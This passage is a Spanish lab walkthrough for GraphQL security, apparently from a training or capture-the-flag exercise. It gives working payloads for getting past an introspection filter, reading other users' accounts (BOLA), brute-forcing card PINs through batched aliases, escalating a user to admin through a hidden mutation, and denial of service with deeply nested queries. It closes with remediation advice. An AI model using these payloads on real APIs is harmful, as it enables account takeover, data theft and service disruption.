# ◈ GraphQL

**Endpoint:** `POST /graphql` (UI en `/graphiql.html`). Acepta una operación `{query, variables}` o un **arreglo** de operaciones (batching).

**Herramientas:** InQL (Burp), GraphQL Voyager, graphw00f (fingerprinting), clairvoyance (reconstruir el esquema sin introspección), Altair, `graphql-cop`.

### <a id="gql-introspection"></a>Bypass del bloqueo de introspección ★★
<details><summary>🧭 Ruta de explotación</summary>

1. La query de introspección estándar devuelve `GraphQL introspection is disabled`.
2. Las sugerencias siguen activas: `{ acount }` → *Did you mean "account"?* Así se puede reconstruir el esquema con **clairvoyance**.
3. El bloqueo es una regex `/__schema\s*\{/`. GraphQL ignora comentarios y comas, así que basta con romper el patrón:
   ```graphql
   query { __schema #x
     { types { name description fields { name } } } }
   ```
   Otras opciones: `__schema,{`, usar `__type(name:"Query"){ fields { name } }`, o enviar la query por GET si existiera.
4. En `InternalConfig` está la descripción con la flag; también descubres la mutación oculta `setUserRole`.

</details>

### <a id="gql-bola"></a>BOLA en `account(number)` ★★
<details><summary>🧭 Ruta de explotación</summary>

```graphql
{ account(number: "CA-1002") { number balance privateNotes owner { fullName } } }
```

</details>

### <a id="gql-alias-bruteforce"></a>Fuerza bruta con aliases (bypass de rate limit) ★★★
<details><summary>🧭 Ruta de explotación</summary>

1. `verifyCardPin(cardId, pin)` tiene un límite de **5 peticiones HTTP por minuto**.
2. Una sola petición puede contener miles de operaciones con alias:
   ```graphql
   mutation {
     p0000: verifyCardPin(cardId: 501, pin: "0000") { valid flag }
     p0001: verifyCardPin(cardId: 501, pin: "0001") { valid flag }
     ...
   }
   ```
3. Genera 2500 aliases por petición (4 peticiones = 10,000 PINs):
   ```js
   'mutation {' + Array.from({length:2500},(_,i)=>`p${i}: verifyCardPin(cardId:501, pin:"${String(i).padStart(4,'0')}"){valid flag}`).join('\n') + '}'
   ```
   o usa `tools/turbo-intruder/graphql_alias_pin.py`.
4. El batching (`[{query},{query},...]`) cuenta como **una** petición.

</details>

### <a id="gql-bfla"></a>Mutación oculta sin autorización ★★★
<details><summary>🧭 Ruta de explotación</summary>

```graphql
mutation { setUserRole(userId: 3, role: "admin") { username role } }
```
Luego vuelve a iniciar sesión (el JWT nuevo traerá `role: admin`).

</details>

### <a id="gql-depth"></a>Consultas sin límite de profundidad ★★
<details><summary>🧭 Ruta de explotación</summary>

```graphql
{ me { accounts { owner { accounts { owner { accounts { owner { accounts { number } } } } } } } } }
```
Con ciclos `User ↔ Account` un atacante multiplica el costo de forma exponencial (DoS). Combínalo con aliases y fragments.

</details>

**Remediación:** autorización en cada resolver (no en el gateway); límite de profundidad, complejidad y número de aliases/operaciones (graphql-depth-limit, graphql-cost-analysis); rate limit por operación; introspección y sugerencias deshabilitadas en producción con el mecanismo nativo, no con regex; persisted queries.
